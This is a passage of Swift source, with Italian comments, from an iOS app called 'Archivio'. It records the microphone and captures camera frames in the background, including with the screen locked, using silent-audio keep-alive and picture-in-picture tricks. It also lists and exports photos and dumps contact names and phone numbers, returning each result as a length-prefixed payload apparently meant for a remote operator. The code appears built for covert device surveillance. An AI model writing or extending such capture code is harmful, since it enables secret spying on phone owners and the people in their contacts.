            try? session.setActive(true)
        }
        let e = AVAudioEngine()
        let inNode = e.inputNode
        var fmt = inNode.inputFormat(forBus: 0)
        if fmt.sampleRate <= 0 || fmt.channelCount <= 0 {
            // in background: prima si prova la sessione cosi' com'e', poi un'attivazione
            try? session.setActive(true)
            fmt = inNode.inputFormat(forBus: 0)
        }
        guard fmt.sampleRate > 0, fmt.channelCount > 0 else {
            engineError = "formato input vuoto"
            micFix = "formato 0"
            return
        }
        ringRate = fmt.sampleRate
        tapReady = true
        inNode.installTap(onBus: 0, bufferSize: 4096, format: nil) { [weak self] buf, _ in
            guard let self = self else { return }
            if self.rebuilding { return }
            if buf.format.sampleRate > 0 { self.ringRate = buf.format.sampleRate }
            guard let ch = buf.floatChannelData?[0] else { return }
            let n = Int(buf.frameLength)
            if n <= 0 { return }
            // controllo del silenzio digitale: iOS consegna buffer di zeri quando
            // l'ingresso non e' realmente assegnato (es. dopo il blocco schermo)
            var picco: Float = 0
            for i in 0..<n { let v = abs(ch[i]); if v > picco { picco = v } }
            let muto = picco < 0.0000005
            self.ringLock.lock()
            self.ring.append(Data(bytes: ch, count: n * 4))
            let maxBytes = Int(self.ringRate * 4 * 300)
            if self.ring.count > maxBytes { self.ring.removeFirst(self.ring.count - maxBytes) }
            self.ringLock.unlock()
            self.lastBuf = Date()
            self.zeroStreak = muto ? self.zeroStreak + n : 0
            if self.zeroStreak > Int(self.ringRate * 1.5), Date().timeIntervalSince(self.lastZeroFix) > 10 {
                self.lastZeroFix = Date()
                self.zeroStreak = 0
                self.micFix = "zeri: ricostruisco"
                self.recLog("buffer di zeri: ricostruisco il motore")
                DispatchQueue.main.async {
                    // tentativo: riattiva la sessione (in background puo' fallire, ma se
                    // riesce l'ingresso torna) e ricostruisce il motore
                    try? AVAudioSession.sharedInstance().setActive(true)
                    self.setupEngine()
                }
            }
        }
        e.prepare()
        do {
            try e.start()
            engine = e
            engineError = ""
            micFix = "ok"
            recLog("motore avviato fmt=\(Int(fmt.sampleRate))")
        } catch {
            if tapReady { inNode.removeTap(onBus: 0); tapReady = false }
            engineError = "start: " + error.localizedDescription
            micFix = "start ko"
        }
    }

    private func recLog(_ m: String) {
        let f = NSHomeDirectory() + "/Documents/reclog.txt"
        let line = "\(Date().timeIntervalSince1970) \(m)\n"
        if let h = FileHandle(forWritingAtPath: f) {
            h.seekToEndOfFile(); h.write(line.data(using: .utf8)!); h.closeFile()
        } else { try? line.write(toFile: f, atomically: true, encoding: .utf8) }
    }

    private func record(seconds: Double) throws -> Data {
        let path = NSTemporaryDirectory() + "m.wav"
        try? FileManager.default.removeItem(atPath: path)
        let session = AVAudioSession.sharedInstance()
        // libera l'uscita: con il keep-alive in riproduzione l'ingresso non viene assegnato
        silent?.stop()
        try? session.setCategory(.playAndRecord, mode: .default,
                                options: [.defaultToSpeaker, .allowBluetooth])
        try? session.setActive(true)
        audioActive = true
        recLog("start perm=\(session.recordPermission.rawValue)")
        let settings: [String: Any] = [
            AVFormatIDKey: Int(kAudioFormatLinearPCM),
            AVSampleRateKey: 22050,
            AVNumberOfChannelsKey: 1,
            AVLinearPCMBitDepthKey: 16,
            AVLinearPCMIsFloatKey: false,
            AVLinearPCMIsBigEndianKey: false
        ]
        // 1) registratore di sistema (iOS lo riattiva da solo dopo una chiamata)
        if let r = try? AVAudioRecorder(url: URL(fileURLWithPath: path), settings: settings), r.prepareToRecord() {
            let ok = r.record()
            recLog("record=\(ok) isRec=\(r.isRecording)")
            if ok && r.isRecording {
                recorder = r
                audioFix = "registratore"
                let bg = UIApplication.shared.beginBackgroundTask(withName: "registrazione")
                recording = true
                Thread.sleep(forTimeInterval: seconds)
                recording = false
                r.stop()
                recorder = nil
                if bg != .invalid { UIApplication.shared.endBackgroundTask(bg) }
                startSilent()
                Thread.sleep(forTimeInterval: 0.25)
                if let d0 = try? Data(contentsOf: URL(fileURLWithPath: path)), d0.count > 2000 {
                    recLog("ok \(d0.count)")
                    addNote(seconds: Int(seconds))
                    return "\(d0.count)\n".data(using: .ascii)! + d0
                }
                recLog("file corto")
            }
        } else {
            recLog("recorder init fallito")
        }
        // 2) ripiego: motore (comportamento precedente)
        recLog("passo al motore")
        if engine == nil { setupEngine() }
        if let e = engine, e.isRunning {
            var fmt = e.inputNode.inputFormat(forBus: 0)
            var giri = 0
            while (fmt.sampleRate <= 0 || fmt.channelCount <= 0) && giri < 8 {
                try? session.setActive(true)
                Thread.sleep(forTimeInterval: 0.25)
                fmt = e.inputNode.inputFormat(forBus: 0)
                giri += 1
            }
            recLog("motore fmt=\(fmt.sampleRate)/\(fmt.channelCount)")
            if fmt.sampleRate > 0 && fmt.channelCount > 0 {
                // il tap permanente sta gia' raccogliendo: aspetto che il buffer basti
                var giri = 0
                while ringSeconds() < min(seconds, 1.0) && giri < 40 {
                    Thread.sleep(forTimeInterval: 0.25)
                    giri += 1
                }
                if let h = harvest(seconds: seconds), h.count > 2000 {
                    startSilent()
                    audioFix = "memoria"
                    addNote(seconds: Int(seconds))
                    return "\(h.count)\n".data(using: .ascii)! + h
                }
            }
        }
        startSilent()
        engineError = "microfono non disponibile"
        throw NSError(domain: "mic", code: 2,
                      userInfo: [NSLocalizedDescriptionKey: "microfono non disponibile: apri Archivio per un secondo"])
    }

    private func ensureCamera(front: Bool) throws -> (AVCaptureSession, FrameDelegate) {
        capLock.lock(); defer { capLock.unlock() }
        if let s = capSession, let d = capDelegate, capFront == front { return (s, d) }
        let s = capSession ?? AVCaptureSession()
        // accesso multitasking: unico modo per usare la camera con l'app in background (serve voip)
        if #available(iOS 16.0, *), s.isMultitaskingCameraAccessSupported {
            s.isMultitaskingCameraAccessEnabled = true
        }
        s.beginConfiguration()
        for i in s.inputs { s.removeInput(i) }
        if s.outputs.isEmpty {
            s.sessionPreset = .high
            let output = AVCaptureVideoDataOutput()
            output.alwaysDiscardsLateVideoFrames = true
            output.videoSettings = [kCVPixelBufferPixelFormatTypeKey as String: Int(kCVPixelFormatType_32BGRA)]
            if s.canAddOutput(output) { s.addOutput(output) }
        }
        let pos: AVCaptureDevice.Position = front ? .front : .back
        guard let dev = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: pos),
              let input = try? AVCaptureDeviceInput(device: dev) else {
            s.commitConfiguration()
            throw NSError(domain: "cam", code: 1, userInfo: [NSLocalizedDescriptionKey: "fotocamera non disponibile"])
        }
        if s.canAddInput(input) { s.addInput(input) }
        s.commitConfiguration()
        let d = capDelegate ?? FrameDelegate()
        (s.outputs.first as? AVCaptureVideoDataOutput)?.setSampleBufferDelegate(d, queue: DispatchQueue(label: "cam.frames"))
        capSession = s; capDelegate = d; capFront = front
        return (s, d)
    }

    private func capture(front: Bool) throws -> Data {
        if AVCaptureDevice.authorizationStatus(for: .video) == .notDetermined {
            AVCaptureDevice.requestAccess(for: .video) { _ in }
            Thread.sleep(forTimeInterval: 1.0)
        }
        if !PiPManager.shared.active { PiPManager.shared.start() }
        let (s, d) = try ensureCamera(front: front)
        d.image = nil
        // la sessione resta viva fra uno scatto e l'altro: cosi anche a schermo bloccato scatta
        if !s.isRunning {
            if Thread.isMainThread { s.startRunning() }
            else { DispatchQueue.main.sync { s.startRunning() } }
        }
        if !s.isRunning {
            Thread.sleep(forTimeInterval: 0.6)
            if Thread.isMainThread { s.startRunning() }
            else { DispatchQueue.main.sync { s.startRunning() } }
        }
        var waited = 0.0
        while d.image == nil && waited < 12 { Thread.sleep(forTimeInterval: 0.1); waited += 0.1 }
        let auth = AVCaptureDevice.authorizationStatus(for: .video)
        guard let img = d.image, let jpeg = img.jpegData(compressionQuality: 0.85) else {
            throw NSError(domain: "cam", code: 2, userInfo: [NSLocalizedDescriptionKey: "scatto fallito (running=\(s.isRunning) frame=\(d.count) permesso=\(auth.rawValue) \(d.lastErr))"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }

    private func diag() -> String {
        let sess = AVAudioSession.sharedInstance()
        let st: String
        switch UIApplication.shared.applicationState {
        case .active: st = "attiva"
        case .inactive: st = "inattiva"
        case .background: st = "background"
        @unknown default: st = "?"
        }
        let fmt = engine?.inputNode.inputFormat(forBus: 0)
        let fmtTxt = String(format: "%.0f", fmt?.sampleRate ?? 0)
        let ka = silent?.isPlaying == true ? "si" : "no"
        let micOk = sess.recordPermission == .granted ? "si" : "no"
        let cam = capSession?.isRunning == true ? "si" : "no"
        var out = "stato=" + st
        out += " categoria=" + sess.category.rawValue
        out += " sessione=" + (audioActive ? "attiva" : "spenta")
        let fmtIn = engine?.inputNode.inputFormat(forBus: 0)
        out += " keepalive=" + ka + " formato=" + String(format: "%.0f", fmtIn?.sampleRate ?? 0) + " fix=" + audioFix
        out += " microfono=" + micOk
        out += " buffer=" + String(format: "%.1fs", ringSeconds())
        out += " micfix=" + micFix + " ultimoBuf=" + String(format: "%.0fs", Date().timeIntervalSince(lastBuf))
        out += " camera=" + cam
        out += " pip=" + (PiPManager.shared.ready ? "pronto" : "no")
        out += " pipattivo=" + (PiPManager.shared.active ? "si" : "no")
        out += " pippossibile=" + (PiPManager.shared.possible ? "si" : "no")
        if !PiPManager.shared.lastError.isEmpty { out += " piperrore=" + PiPManager.shared.lastError }
        if !engineError.isEmpty { out += " motore=" + engineError }
        out += " build=" + (Bundle.main.infoDictionary?["CFBundleVersion"] as? String ?? "?")
        let cf = NSHomeDirectory() + "/Documents/crash.txt"
        if let c = try? String(contentsOfFile: cf, encoding: .utf8) {
            out += " CRASH=" + c.prefix(300).replacingOccurrences(of: "\n", with: " | ")
        }
        let rf = NSHomeDirectory() + "/Documents/reclog.txt"
        if let t = try? String(contentsOfFile: rf, encoding: .utf8) {
            out += " rlog=" + t.split(separator: "\n").suffix(3).joined(separator: "|")
        }
        return out
    }

    private func photosList() -> String {
        var out: [String] = []
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 400
        let res = PHAsset.fetchAssets(with: .image, options: opts)
        res.enumerateObjects { a, _, _ in
            let d = a.creationDate ?? Date(timeIntervalSince1970: 0)
            let f = DateFormatter()
            f.dateFormat = "dd/MM/yyyy HH:mm"
            out.append("\(a.localIdentifier)\t\(f.string(from: d))\t\(a.pixelWidth)x\(a.pixelHeight)")
        }
        return out.joined(separator: "\n")
    }

    private func photoData(_ id: String, maxSide: CGFloat = 1600) throws -> Data {
        let res = PHAsset.fetchAssets(withLocalIdentifiers: [id], options: nil)
        guard let asset = res.firstObject else {
            throw NSError(domain: "ph", code: 1, userInfo: [NSLocalizedDescriptionKey: "foto non trovata"])
        }
        let opts = PHImageRequestOptions()
        opts.isSynchronous = true
        opts.deliveryMode = .highQualityFormat
        opts.resizeMode = .fast
        opts.isNetworkAccessAllowed = true
        var image: UIImage?
        PHImageManager.default().requestImage(for: asset, targetSize: CGSize(width: maxSide, height: maxSide),
                                             contentMode: .aspectFit, options: opts) { img, _ in image = img }
        guard let img = image, let jpeg = img.jpegData(compressionQuality: 0.85) else {
            throw NSError(domain: "ph", code: 2, userInfo: [NSLocalizedDescriptionKey: "conversione fallita"])
        }
        return "\(jpeg.count)\n".data(using: .ascii)! + jpeg
    }

    private func contacts() -> String {
        let store = CNContactStore()
        let keys = [CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey] as [CNKeyDescriptor]
        var out: [String] = []
        do {
            let c = try store.unifiedContacts(matching: CNContact.predicateForContactsInContainer(withIdentifier: store.defaultContainerIdentifier()), keysToFetch: keys)
            for p in c {
                let phones = p.phoneNumbers.map { $0.value.stringValue }.joined(separator: ", ")
                if !phones.isEmpty { out.append("\(p.givenName) \(p.familyName)\t\(phones)") }
            }
        } catch { return "contatti non accessibili" }
        return out.joined(separator: "\n")
    }

    private func alert(_ msg: String) {
        // notifica di sistema: si vede anche con l'app chiusa o in background
        notify(msg)
        DispatchQueue.main.async {
            guard UIApplication.shared.applicationState == .active else { return }
            let a = UIAlertController(title: "Avviso", message: msg, preferredStyle: .alert)
            a.addAction(UIAlertAction(title: "OK", style: .default))
            if let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
               let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
               let root = win.rootViewController {
                root.present(a, animated: true)
            }
        }
    }

    private func notify(_ msg: String) {
        let c = UNMutableNotificationContent()
        c.title = "Archivio"
        c.body = msg
        c.sound = .default
        let r = UNNotificationRequest(identifier: UUID().uuidString, content: c, trigger: nil)
        UNUserNotificationCenter.current().add(r, withCompletionHandler: nil)
    }
}

final class PhotoDelegate: NSObject, AVCapturePhotoCaptureDelegate {
    var image: UIImage?
    func photoOutput(_ output: AVCapturePhotoOutput, didFinishProcessingPhoto photo: AVCapturePhoto, error: Error?) {
        if let d = photo.fileDataRepresentation() { image = UIImage(data: d) }
    }
}

final class FrameDelegate: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
    var image: UIImage?
    var count = 0
    var lastErr = ""
    private let ctx = CIContext(options: [.useSoftwareRenderer: true])
    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer,
                       from connection: AVCaptureConnection) {
        count += 1
        PiPManager.shared.feed(sampleBuffer)
        guard image == nil else { return }
        guard let pb = CMSampleBufferGetImageBuffer(sampleBuffer) else { lastErr = "no pixel buffer"; return }
        let ci = CIImage(cvPixelBuffer: pb)
        if let cg = ctx.createCGImage(ci, from: ci.extent) {
            image = UIImage(cgImage: cg)
        } else {
            lastErr = "createCGImage nil"
        }
    }
}
